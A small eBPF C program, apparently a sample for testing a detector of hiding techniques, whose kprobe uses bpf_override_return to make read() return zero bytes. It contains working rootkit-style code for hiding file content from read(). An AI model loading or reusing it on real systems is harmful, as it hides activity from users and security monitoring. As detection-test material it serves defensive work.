// read_truncate.bpf.c — the only buffer-free way to hide content from read().
//
// Technique: use bpf_override_return (ID 58) to shorten read()'s return value so
// the caller sees fewer bytes. Avoids bpf_probe_write_user, but:
//   (a) bpf_override_return is itself a watched helper (detector still catches it), and
//   (b) it can only truncate from the END of what was read — it cannot remove a
//       line/region in the MIDDLE, so it is not a general content-hide.
//
// Static helper-set demo; classic-style helper decls; kprobe/ section.

static long (*bpf_override_return)(void *ctx, unsigned long rc) = (void *)58;

__attribute__((section("kprobe/hide_read_truncate"), used))
int hide_read_truncate(void *ctx)
{
    bpf_override_return(ctx, 0);   // <-- helper 58; shortens read() (trailing only)
    return 0;
}

char _license[] __attribute__((section("license"), used)) = "GPL";
